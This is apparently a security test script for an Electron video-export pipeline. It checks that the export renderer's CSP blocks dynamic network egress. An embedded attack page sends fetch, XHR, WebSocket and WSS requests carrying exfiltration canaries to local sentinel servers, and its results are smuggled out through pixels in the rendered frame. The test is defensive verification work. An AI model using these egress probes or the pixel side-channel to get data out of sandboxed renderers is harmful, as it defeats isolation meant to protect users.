import assert from "node:assert/strict";
import fs from "node:fs";
import http from "node:http";
import https from "node:https";
import net from "node:net";
import path from "node:path";
import tls from "node:tls";
import { fileURLToPath } from "node:url";
import { app } from "electron";

import { RenderCoordinator } from "../../dist/main/render/renderCoordinator.js";
import { EXPORT_RUNTIME_CSP_META } from "../../dist/worker/adapters/hyperFramesProducerAdapter.js";
import { decodeVideoFrameToPng, extractRawRgbBuffer } from "../../dist/main/verification/visualParity.js";
import { PINNED_RUNTIME } from "../../dist/shared/renderContracts.js";
import { ensureTlsCert } from "../sprint10-gate0/helpers.mjs";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const repoRoot = path.resolve(__dirname, "..", "..");
const runDir = path.join(__dirname, `.run-export-iso-${process.pid}`);
const reportPath = path.join(__dirname, "export_dynamic_egress_report.json");

fs.rmSync(runDir, { recursive: true, force: true });
fs.mkdirSync(path.join(runDir, "ud"), { recursive: true });
fs.mkdirSync(path.join(runDir, "tmp"), { recursive: true });
app.setPath("userData", path.join(runDir, "ud"));
app.setPath("temp", path.join(runDir, "tmp"));
app.disableHardwareAcceleration();

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/**
 * Wraps an HTTP or HTTPS server inside a raw net.Server so every incoming TCP socket
 * and byte (including failed/aborted TLS ClientHellos) is counted before TLS/HTTP parsing.
 */
function createInstrumentedSentinel(label, tlsCreds = null) {
  let tcpConnectionCount = 0;
  let closedBytesReceived = 0;
  const socketBaseline = new Map();
  let httpRequests = [];
  let wsUpgrades = [];
  let tlsErrors = [];
  const openSockets = new Set();

  const innerServer = tlsCreds
    ? https.createServer({ pfx: tlsCreds.pfx, passphrase: tlsCreds.passphrase }, onHttpRequest)
    : http.createServer(onHttpRequest);

  function onHttpRequest(req, res) {
    const chunks = [];
    req.on("data", (d) => chunks.push(d));
    req.on("end", () => {
      httpRequests.push({
        label,
        method: req.method,
        url: req.url,
        host: req.headers.host ?? null,
        bodyBytes: Buffer.concat(chunks).length,
      });
      res.writeHead(200, {
        "Content-Type": "application/json",
        "Access-Control-Allow-Origin": "*",
        "Cache-Control": "no-store",
      });
      res.end(JSON.stringify({ sentinel: label, ok: true }));
    });
  }

  innerServer.on("upgrade", (req, socket) => {
    wsUpgrades.push({
      label,
      url: req.url,
      host: req.headers.host ?? null,
      upgrade: req.headers.upgrade ?? null,
    });
    socket.write(
      "HTTP/1.1 101 Switching Protocols\r\n" +
        "Upgrade: websocket\r\n" +
        "Connection: Upgrade\r\n\r\n"
    );
    socket.end();
  });

  innerServer.on("tlsClientError", (err) => {
    tlsErrors.push(String(err?.message || err));
  });

  const tcpGate = net.createServer((sock) => {
    tcpConnectionCount += 1;
    openSockets.add(sock);
    socketBaseline.set(sock, 0);
    sock.once("close", () => {
      const base = socketBaseline.get(sock) ?? 0;
      closedBytesReceived += Math.max(0, (sock.bytesRead || 0) - base);
      openSockets.delete(sock);
      socketBaseline.delete(sock);
    });
    innerServer.emit("connection", sock);
  });

  function currentBytesReceived() {
    let activeBytes = 0;
    for (const sock of openSockets) {
      const base = socketBaseline.get(sock) ?? 0;
      activeBytes += Math.max(0, (sock.bytesRead || 0) - base);
    }
    return closedBytesReceived + activeBytes;
  }

  return {
    async listen() {
      await new Promise((resolve, reject) => {
        tcpGate.once("error", reject);
        tcpGate.listen(0, "127.0.0.1", () => resolve());
      });
      return tcpGate.address().port;
    },
    snapshot() {
      return {
        tcpConnectionCount,
        bytesReceived: currentBytesReceived(),
        httpRequestCount: httpRequests.length,
        wsUpgradeCount: wsUpgrades.length,
        tlsErrorCount: tlsErrors.length,
        openSocketCount: openSockets.size,
        httpRequests: [...httpRequests],
        wsUpgrades: [...wsUpgrades],
        tlsErrors: [...tlsErrors],
      };
    },
    async reset() {
      for (const sock of openSockets) {
        try {
          sock.destroy();
        } catch {}
      }
      await sleep(50);
      tcpConnectionCount = 0;
      closedBytesReceived = 0;
      for (const sock of openSockets) {
        socketBaseline.set(sock, sock.bytesRead || 0);
      }
      httpRequests = [];
      wsUpgrades = [];
      tlsErrors = [];
    },
    async close() {
      for (const s of openSockets) {
        try {
          s.destroy();
        } catch {}
      }
      await new Promise((res) => tcpGate.close(() => res()));
      try {
        innerServer.close();
      } catch {}
    },
  };
}

function sendRawWsUpgrade(host, port, useTls) {
  return new Promise((resolve, reject) => {
    const reqText =
      `GET /positive-control-${useTls ? "wss" : "ws"} HTTP/1.1\r\n` +
      `Host: ${host}:${port}\r\n` +
      `Upgrade: websocket\r\n` +
      `Connection: Upgrade\r\n` +
      `Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n` +
      `Sec-WebSocket-Version: 13\r\n\r\n`;

    const sock = useTls
      ? tls.connect({ host, port, rejectUnauthorized: false })
      : net.connect({ host, port });

    let acc = "";
    const timer = setTimeout(() => {
      sock.destroy();
      reject(new Error("Positive control WS upgrade timed out"));
    }, 5000);

    const connectEvent = useTls ? "secureConnect" : "connect";
    sock.once(connectEvent, () => {
      sock.write(reqText);
    });
    sock.on("data", (chunk) => {
      acc += chunk.toString("utf8");
      if (acc.includes("101 Switching Protocols")) {
        clearTimeout(timer);
        sock.end();
        resolve(acc.split("\r\n")[0]);
      }
    });
    sock.once("error", (err) => {
      clearTimeout(timer);
      reject(err);
    });
  });
}

function sendTlsHttpGet(host, port, reqPath) {
  return new Promise((resolve, reject) => {
    const req = https.request(
      { host, port, path: reqPath, method: "GET", rejectUnauthorized: false, agent: false, headers: { Connection: "close" } },
      (res) => {
        const chunks = [];
        res.on("data", (c) => chunks.push(c));
        res.on("end", () => resolve({ status: res.statusCode, body: Buffer.concat(chunks).toString("utf8") }));
      }
    );
    req.once("error", reject);
    req.end();
  });
}

function decodeTelemetryPayloadFromPng(pngPath) {
  const { width, height, data } = extractRawRgbBuffer(pngPath);
  const cols = Math.floor(width / 4);
  const readBit = (bitIdx) => {
    const col = bitIdx % cols;
    const row = Math.floor(bitIdx / cols);
    const x = col * 4 + 2;
    const y = row * 4 + 2;
    assert.ok(x < width && y < height, `Telemetry pixel overflow at (${x}, ${y}) for ${width}x${height}`);
    return data[(y * width + x) * 3] > 128 ? 1 : 0;
  };
  const readByte = (byteIdx) => {
    let val = 0;
    for (let b = 0; b < 8; b += 1) {
      val |= readBit(byteIdx * 8 + b) << b;
    }
    return val;
  };
  const magic = String.fromCharCode(readByte(0), readByte(1), readByte(2), readByte(3));
  assert.equal(magic, "MFEX", `Expected MFEX telemetry preamble in rendered frame, got "${magic}"`);
  const len = readByte(4) | (readByte(5) << 8);
  assert.ok(len > 10 && len < 7000, `Unexpected telemetry byte length: ${len}`);
  const buf = Buffer.alloc(len);
  for (let i = 0; i < len; i += 1) {
    buf[i] = readByte(6 + i);
  }
  return JSON.parse(buf.toString("utf8"));
}

function classifyScenario({ attempted, scriptOk, sentinelDelta, cspEvents, apiName }) {
  const sentinelHit =
    sentinelDelta.tcpConnectionCount > 0 ||
    sentinelDelta.bytesReceived > 0 ||
    sentinelDelta.httpRequestCount > 0 ||
    sentinelDelta.wsUpgradeCount > 0 ||
    sentinelDelta.tlsErrorCount > 0;

  if (sentinelHit || scriptOk) {
    return {
      status: "FAIL",
      reason: `Network egress reached sentinel or request succeeded (${JSON.stringify(sentinelDelta)})`,
    };
  }
  if (!attempted) {
    return {
      status: "INCONCLUSIVE",
      reason: `${apiName} attack probe was not executed`,
    };
  }
  const hasRelevantCspEvent = cspEvents.some(
    (ev) => ev.effectiveDirective === "connect-src" || String(ev.violatedDirective || "").startsWith("connect-src")
  );
  if (!hasRelevantCspEvent) {
    return {
      status: "INCONCLUSIVE",
      reason: `${apiName} failed with 0 sentinel hits, but no connect-src securitypolicyviolation event was observed to prove CSP caused the block`,
    };
  }
  return {
    status: "PASS",
    reason: `${apiName} attempted dynamically, blocked by CSP connect-src 'self' (securitypolicyviolation recorded), with 0 TCP/HTTP/WS/bytes at sentinel`,
  };
}

async function main() {
  const tlsCreds = ensureTlsCert(path.join(runDir, "tls"));
  const httpWsSentinel = createInstrumentedSentinel("http-ws-127", null);
  const httpsWssSentinel = createInstrumentedSentinel("https-wss-127", tlsCreds);
  const coordinator = new RenderCoordinator();

  try {
    const httpPort = await httpWsSentinel.listen();
    const tlsPort = await httpsWssSentinel.listen();

    // =========================================================================
    // PHASE 2: Positive Control Verification from Node
    // =========================================================================
    const posHttpRes = await fetch(`http://127.0.0.1:${httpPort}/positive-control-http`, {
      headers: { Connection: "close" },
    });
    assert.equal(posHttpRes.status, 200);
    await posHttpRes.text();
    const posWsStatus = await sendRawWsUpgrade("127.0.0.1", httpPort, false);
    assert.ok(posWsStatus.includes("101"));

    const posHttpsRes = await sendTlsHttpGet("127.0.0.1", tlsPort, "/positive-control-https");
    assert.equal(posHttpsRes.status, 200);
    const posWssStatus = await sendRawWsUpgrade("127.0.0.1", tlsPort, true);
    assert.ok(posWssStatus.includes("101"));

    const positiveControl = {
      httpWsSentinel: httpWsSentinel.snapshot(),
      httpsWssSentinel: httpsWssSentinel.snapshot(),
    };
    assert.ok(positiveControl.httpWsSentinel.tcpConnectionCount >= 2);
    assert.ok(positiveControl.httpWsSentinel.httpRequestCount >= 1);
    assert.ok(positiveControl.httpWsSentinel.wsUpgradeCount >= 1);
    assert.ok(positiveControl.httpWsSentinel.bytesReceived > 0);
    assert.ok(positiveControl.httpsWssSentinel.tcpConnectionCount >= 2);
    assert.ok(positiveControl.httpsWssSentinel.httpRequestCount >= 1);
    assert.ok(positiveControl.httpsWssSentinel.wsUpgradeCount >= 1);
    assert.ok(positiveControl.httpsWssSentinel.bytesReceived > 0);

    // Reset counters immediately before Chromium Export test
    await httpWsSentinel.reset();
    await httpsWssSentinel.reset();
    const sentinelBeforeExport = {
      httpWsSentinel: httpWsSentinel.snapshot(),
      httpsWssSentinel: httpsWssSentinel.snapshot(),
    };

    // =========================================================================
    // PHASE 3: Runtime Dynamic HTTP/HTTPS/WS/WSS Attack Inside Real Export Pipeline
    // =========================================================================
    const attackStage = path.join(runDir, "attack-stage");
    fs.mkdirSync(path.join(attackStage, "assets"), { recursive: true });
    fs.copyFileSync(
      path.join(repoRoot, "poc", "hyperframes-spike", "assets", "gsap.min.js"),
      path.join(attackStage, "assets", "gsap.min.js")
    );
    fs.writeFileSync(
      path.join(attackStage, "assets", "local-ok.json"),
      JSON.stringify({ localControl: true }),
      "utf8"
    );

    fs.writeFileSync(
      path.join(attackStage, "index.html"),
      `<!doctype html>
      <html>
      <head>
        <meta charset="UTF-8" />
        <meta http-equiv="Content-Security-Policy" content="default-src *; connect-src *; script-src * 'unsafe-inline';" />
        <script src="./assets/gsap.min.js"></script>
      </head>
      <body style="margin:0;width:1280px;height:720px;background:#000000;overflow:hidden;">
        <div id="root" data-composition-id="main" data-start="0" data-duration="0.2" data-width="1280" data-height="720" data-fps="30">
          <canvas id="telemetry" width="1280" height="720"></canvas>
        </div>
        <script>
          const httpHostPort = "127.0.0.1:" + String(${httpPort});
          const tlsHostPort = "127.0.0.1:" + String(${tlsPort});
          const urlHttpFetch = ["http:", "", httpHostPort, "attack-fetch"].join("/");
          const urlHttpXhr = ["http:", "", httpHostPort, "attack-xhr"].join("/");
          const urlWs = ["ws:", "", httpHostPort, "attack-ws"].join("/");
          const urlHttpsFetch = ["https:", "", tlsHostPort, "attack-https"].join("/");
          const urlWss = ["wss:", "", tlsHostPort, "attack-wss"].join("/");

          const probePromise = (async () => {
            const allCspViolations = [];
            document.addEventListener("securitypolicyviolation", (e) => {
              allCspViolations.push({
                violatedDirective: e.violatedDirective,
                effectiveDirective: e.effectiveDirective,
                blockedURI: e.blockedURI,
                originalPolicy: e.originalPolicy,
              });
            });

            const sliceCsp = (startIdx) => allCspViolations.slice(startIdx);
            const observedCspMetaTags = Array.from(
              document.querySelectorAll('meta[http-equiv="Content-Security-Policy"]')
            ).map((el) => el.getAttribute("content") || "");

            // 1. Dynamic fetch -> HTTP sentinel
            const c1 = allCspViolations.length;
            const fetchHttp = { attempted: false, ok: false, errorName: null, errorMessage: null };
            if (typeof fetch === "function") {
              fetchHttp.attempted = true;
              try {
                const r = await fetch(urlHttpFetch);
                fetchHttp.ok = r.ok;
              } catch (err) {
                fetchHttp.errorName = String((err && err.name) || "Error");
                fetchHttp.errorMessage = String((err && err.message) || err);
              }
            }
            await new Promise((r) => setTimeout(r, 80));
            fetchHttp.cspEvents = sliceCsp(c1);

            // 2. Dynamic XMLHttpRequest -> HTTP sentinel
            const c2 = allCspViolations.length;
            const xhrHttp = await new Promise((resolve) => {
              if (typeof XMLHttpRequest !== "function") {
                resolve({ attempted: false, ok: false, errorName: null, errorMessage: "API unavailable" });
                return;
              }
              const out = { attempted: true, ok: false, status: 0, errorName: null, errorMessage: null };
              try {
                const xhr = new XMLHttpRequest();
                xhr.open("GET", urlHttpXhr, true);
                xhr.onload = () => {
                  out.status = xhr.status;
                  out.ok = xhr.status >= 200 && xhr.status < 400;
                  resolve(out);
                };
                xhr.onerror = () => {
                  out.errorName = "ProgressErrorEvent";
                  out.errorMessage = "XHR onerror fired";
                  resolve(out);
                };
                xhr.ontimeout = () => {
                  out.errorName = "TimeoutError";
                  out.errorMessage = "XHR timeout";
                  resolve(out);
                };
                xhr.send();
              } catch (err) {
                out.errorName = String((err && err.name) || "Error");
                out.errorMessage = String((err && err.message) || err);
                resolve(out);
              }
            });
            await new Promise((r) => setTimeout(r, 80));
            xhrHttp.cspEvents = sliceCsp(c2);

            // 3. Dynamic WebSocket -> WS sentinel
            const c3 = allCspViolations.length;
            const wsProbe = await new Promise((resolve) => {
              if (typeof WebSocket !== "function") {
                resolve({ attempted: false, ok: false, errorName: null, errorMessage: "API unavailable" });
                return;
              }
              const out = { attempted: true, ok: false, opened: false, closed: false, closeCode: null, errorName: null, errorMessage: null };
              let done = false;
              const finish = () => {
                if (!done) {
                  done = true;
                  resolve(out);
                }
              };
              try {
                const ws = new WebSocket(urlWs);
                ws.onopen = () => {
                  out.opened = true;
                  out.ok = true;
                  try { ws.send("WS_EXFIL_CANARY"); } catch {}
                  finish();
                };
                ws.onerror = () => {
                  out.errorName = "WebSocketErrorEvent";
                  out.errorMessage = "WS onerror fired";
                };
                ws.onclose = (ev) => {
                  out.closed = true;
                  out.closeCode = ev.code;
                  finish();
                };
                setTimeout(finish, 1500);
              } catch (err) {
                out.errorName = String((err && err.name) || "Error");
                out.errorMessage = String((err && err.message) || err);
                finish();
              }
            });
            await new Promise((r) => setTimeout(r, 80));
            wsProbe.cspEvents = sliceCsp(c3);

            // 4. Dynamic fetch -> HTTPS sentinel
            const c4 = allCspViolations.length;
            const fetchHttps = { attempted: false, ok: false, errorName: null, errorMessage: null };
            if (typeof fetch === "function") {
              fetchHttps.attempted = true;
              try {
                const r = await fetch(urlHttpsFetch);
                fetchHttps.ok = r.ok;
              } catch (err) {
                fetchHttps.errorName = String((err && err.name) || "Error");
                fetchHttps.errorMessage = String((err && err.message) || err);
              }
            }
            await new Promise((r) => setTimeout(r, 80));
            fetchHttps.cspEvents = sliceCsp(c4);

            // 5. Dynamic WebSocket -> WSS sentinel
            const c5 = allCspViolations.length;
            const wssProbe = await new Promise((resolve) => {
              if (typeof WebSocket !== "function") {
                resolve({ attempted: false, ok: false, errorName: null, errorMessage: "API unavailable" });
                return;
              }
              const out = { attempted: true, ok: false, opened: false, closed: false, closeCode: null, errorName: null, errorMessage: null };
              let done = false;
              const finish = () => {
                if (!done) {
                  done = true;
                  resolve(out);
                }
              };
              try {
                const ws = new WebSocket(urlWss);
                ws.onopen = () => {
                  out.opened = true;
                  out.ok = true;
                  try { ws.send("WSS_EXFIL_CANARY"); } catch {}
                  finish();
                };
                ws.onerror = () => {
                  out.errorName = "WebSocketErrorEvent";
                  out.errorMessage = "WSS onerror fired";
                };
                ws.onclose = (ev) => {
                  out.closed = true;
                  out.closeCode = ev.code;
                  finish();
                };
                setTimeout(finish, 1500);
              } catch (err) {
                out.errorName = String((err && err.name) || "Error");
                out.errorMessage = String((err && err.message) || err);
                finish();
              }
            });
            await new Promise((r) => setTimeout(r, 80));
            wssProbe.cspEvents = sliceCsp(c5);

            // Local same-origin control fetch
            let localSameOriginOk = false;
            try {
              const lr = await fetch("./assets/local-ok.json");
              const ld = await lr.json();
              localSameOriginOk = Boolean(lr.ok && ld.localControl === true);
            } catch {}

            const telemetry = {
              dynamicScriptExecuted: true,
              origin: window.location.origin,
              isSecureContext: window.isSecureContext,
              observedCspMetaTags,
              authorConnectWildcardStripped: !observedCspMetaTags.some((c) => c.includes("connect-src *")),
              apis: {
                fetch: typeof fetch === "function",
                XMLHttpRequest: typeof XMLHttpRequest === "function",
                WebSocket: typeof WebSocket === "function",
                sendBeacon: typeof navigator.sendBeacon === "function",
                EventSource: typeof EventSource === "function",
              },
              fetchAttempted: fetchHttp.attempted,
              xhrAttempted: xhrHttp.attempted,
              webSocketAttempted: wsProbe.attempted,
              httpsFetchAttempted: fetchHttps.attempted,
              wssAttempted: wssProbe.attempted,
              probes: { fetchHttp, xhrHttp, wsProbe, fetchHttps, wssProbe },
              totalCspViolations: allCspViolations.length,
              localSameOriginOk,
              gsapLoaded: typeof gsap === "object" && typeof gsap.version === "string",
            };

            const jsonBytes = Array.from(new TextEncoder().encode(JSON.stringify(telemetry)));
            const payload = [
              0x4d, 0x46, 0x45, 0x58, // "MFEX"
              jsonBytes.length & 255,
              (jsonBytes.length >> 8) & 255,
              ...jsonBytes,
            ];
            const canvas = document.getElementById("telemetry");
            const ctx = canvas.getContext("2d");
            ctx.fillStyle = "#000000";
            ctx.fillRect(0, 0, 1280, 720);
            const cols = 320;
            for (let i = 0; i < payload.length; i += 1) {
              const b = payload[i];
              for (let bit = 0; bit < 8; bit += 1) {
                const idx = i * 8 + bit;
                const col = idx % cols;
                const row = Math.floor(idx / cols);
                ctx.fillStyle = (b >> bit) & 1 ? "#ffffff" : "#000000";
                ctx.fillRect(col * 4, row * 4, 4, 4);
              }
            }
          })();

          const tl = gsap.timeline({ paused: true });
          window.__hf = { buildReady: { egressProbe: probePromise } };
          window.renderFrame = async (t) => {
            await probePromise;
            tl.seek(t);
          };
          window.__timelines = {
            main: { duration: () => 0.2, seek: (t) => window.renderFrame(t) },
          };
        </script>
      </body>
      </html>`,
      "utf8"
    );

    const attackMp4 = path.join(runDir, "attack-export.mp4");
    const attackOutcome = await coordinator.render({
      jobId: "candd-export-dynamic-egress",
      stageDir: attackStage,
      entryFile: "index.html",
      outputPath: attackMp4,
      format: "mp4",
      quality: "standard",
      fps: { num: 30, den: 1 },
      sourceMode: "working_copy",
      strictness: "strict",
      stagedAssetRelPaths: ["index.html", "assets/gsap.min.js", "assets/local-ok.json"],
    });
    assert.equal(attackOutcome.preflight.ok, true, "Attack probe preflight must pass (dynamic URLs)");
    assert.equal(attackOutcome.execution.result.status, "complete", "Attack export must complete cleanly");

    await sleep(350);
    const sentinelAfterExport = {
      httpWsSentinel: httpWsSentinel.snapshot(),
      httpsWssSentinel: httpsWssSentinel.snapshot(),
    };

    const attackFrame0Png = path.join(runDir, "attack-frame0.png");
    decodeVideoFrameToPng(attackMp4, 0, attackFrame0Png);
    const clientTelemetry = decodeTelemetryPayloadFromPng(attackFrame0Png);

    // =========================================================================
    // PHASE 4: Evidence Classification (Separate HTTP / HTTPS / WS / WSS)
    // =========================================================================
    const classifications = {
      httpFetch: classifyScenario({
        attempted: clientTelemetry.probes.fetchHttp.attempted,
        scriptOk: clientTelemetry.probes.fetchHttp.ok,
        sentinelDelta: sentinelAfterExport.httpWsSentinel,
        cspEvents: clientTelemetry.probes.fetchHttp.cspEvents,
        apiName: "fetch(HTTP)",
      }),
      httpXhr: classifyScenario({
        attempted: clientTelemetry.probes.xhrHttp.attempted,
        scriptOk: clientTelemetry.probes.xhrHttp.ok,
        sentinelDelta: sentinelAfterExport.httpWsSentinel,
        cspEvents: clientTelemetry.probes.xhrHttp.cspEvents,
        apiName: "XMLHttpRequest(HTTP)",
      }),
      ws: classifyScenario({
        attempted: clientTelemetry.probes.wsProbe.attempted,
        scriptOk: clientTelemetry.probes.wsProbe.ok,
        sentinelDelta: sentinelAfterExport.httpWsSentinel,
        cspEvents: clientTelemetry.probes.wsProbe.cspEvents,
        apiName: "WebSocket(WS)",
      }),
      httpsFetch: classifyScenario({
        attempted: clientTelemetry.probes.fetchHttps.attempted,
        scriptOk: clientTelemetry.probes.fetchHttps.ok,
        sentinelDelta: sentinelAfterExport.httpsWssSentinel,
        cspEvents: clientTelemetry.probes.fetchHttps.cspEvents,
        apiName: "fetch(HTTPS)",
      }),
      wss: classifyScenario({
        attempted: clientTelemetry.probes.wssProbe.attempted,
        scriptOk: clientTelemetry.probes.wssProbe.ok,
        sentinelDelta: sentinelAfterExport.httpsWssSentinel,
        cspEvents: clientTelemetry.probes.wssProbe.cspEvents,
        apiName: "WebSocket(WSS)",
      }),
    };

    // =========================================================================
    // PHASE 5: Normal Offline Export Control Test (GSAP + Local Asset)
    // =========================================================================
    const controlStage = path.join(runDir, "control-stage");
    fs.mkdirSync(path.join(controlStage, "assets"), { recursive: true });
    fs.copyFileSync(
      path.join(repoRoot, "poc", "hyperframes-spike", "assets", "gsap.min.js"),
      path.join(controlStage, "assets", "gsap.min.js")
    );
    fs.writeFileSync(
      path.join(controlStage, "assets", "data.json"),
      JSON.stringify({ xEnd: 320, label: "CONTROL_OK" }),
      "utf8"
    );
    fs.writeFileSync(
      path.join(controlStage, "index.html"),
      `<!doctype html>
      <html>
      <head>
        <meta charset="UTF-8" />
        <script src="./assets/gsap.min.js"></script>
      </head>
      <body style="margin:0;width:640px;height:360px;background:#0f172a;overflow:hidden;">
        <div id="root" data-composition-id="main" data-start="0" data-duration="0.5" data-width="640" data-height="360" data-fps="30">
          <div id="box" style="position:absolute;left:0;top:120px;width:80px;height:80px;background:#22d3ee;"></div>
        </div>
        <script>
          let tl = null;
          const initPromise = (async () => {
            const res = await fetch("./assets/data.json");
            const cfg = await res.json();
            tl = gsap.timeline({ paused: true }).to("#box", { x: cfg.xEnd, duration: 0.5, ease: "none" }, 0);
          })();
          window.__hf = { buildReady: { ctrl: initPromise } };
          window.renderFrame = async (t) => {
            await initPromise;
            tl.seek(t);
          };
          window.__timelines = {
            main: { duration: () => 0.5, seek: (t) => window.renderFrame(t) },
          };
        </script>
      </body>
      </html>`,
      "utf8"
    );

    const controlMp4 = path.join(runDir, "control-export.mp4");
    const controlOutcome = await coordinator.render({
      jobId: "candd-export-control",
      stageDir: controlStage,
      entryFile: "index.html",
      outputPath: controlMp4,
      format: "mp4",
      quality: "draft",
      fps: { num: 30, den: 1 },
      sourceMode: "working_copy",
      strictness: "strict",
      stagedAssetRelPaths: ["index.html", "assets/gsap.min.js", "assets/data.json"],
    });
    assert.equal(controlOutcome.preflight.ok, true);
    assert.equal(controlOutcome.execution.result.status, "complete");

    const f0Png = path.join(runDir, "control-f0.png");
    const fLastPng = path.join(runDir, "control-f14.png");
    decodeVideoFrameToPng(controlMp4, 0, f0Png);
    decodeVideoFrameToPng(controlMp4, 14, fLastPng);
    const f0Rgb = extractRawRgbBuffer(f0Png);
    const fLastRgb = extractRawRgbBuffer(fLastPng);
    const samplePixel = (buf, x, y) => {
      const idx = (y * buf.width + x) * 3;
      return [buf.data[idx], buf.data[idx + 1], buf.data[idx + 2]];
    };
    const pxLeftAt0 = samplePixel(f0Rgb, 40, 160);
    const pxRightAt14 = samplePixel(fLastRgb, 340, 160);
    // Cyan #22d3ee (~[34,211,238]) should be at x=40 at t=0, and around x=298..378 at frame 14 (t=14/30=0.4667 -> x=298.67)
    const gsapMotionVerified = pxLeftAt0[2] > 180 && pxRightAt14[2] > 180;

    const allPassed = Object.values(classifications).every((c) => c.status === "PASS");
    const anyFailed = Object.values(classifications).some((c) => c.status === "FAIL");
    const overallStatus = anyFailed ? "FAIL" : allPassed && gsapMotionVerified ? "PASS" : "INCONCLUSIVE";

    const report = {
      timestamp: new Date().toISOString(),
      pinnedRuntime: PINNED_RUNTIME,
      appliedExportCspMeta: EXPORT_RUNTIME_CSP_META,
      positiveControl,
      sentinelBeforeExport,
      sentinelAfterExport,
      clientTelemetry,
      classifications,
      controlExportTest: {
        status: controlOutcome.execution.result.status,
        framesRendered: controlOutcome.execution.result.framesRendered,
        resolution: `${f0Rgb.width}x${f0Rgb.height}`,
        exportBytes: fs.statSync(controlMp4).size,
        pxLeftAt0,
        pxRightAt14,
        gsapMotionVerified,
      },
      overallStatus,
    };

    fs.writeFileSync(reportPath, JSON.stringify(report, null, 2), "utf8");
    console.log("=== EXPORT DYNAMIC HTTP/HTTPS/WS/WSS EGRESS VERIFICATION ===");
    console.log(JSON.stringify(report, null, 2));
    if (overallStatus !== "PASS") {
      process.exitCode = 1;
    }
  } finally {
    try { await coordinator.shutdown(); } catch {}
    try { await httpWsSentinel.close(); } catch {}
    try { await httpsWssSentinel.close(); } catch {}
  }
}

app.whenReady().then(async () => {
  try {
    await main();
  } catch (err) {
    console.error("EXPORT EGRESS VERIFICATION ERROR:", err);
    process.exitCode = 1;
  } finally {
    app.exit(process.exitCode ?? 0);
  }
});
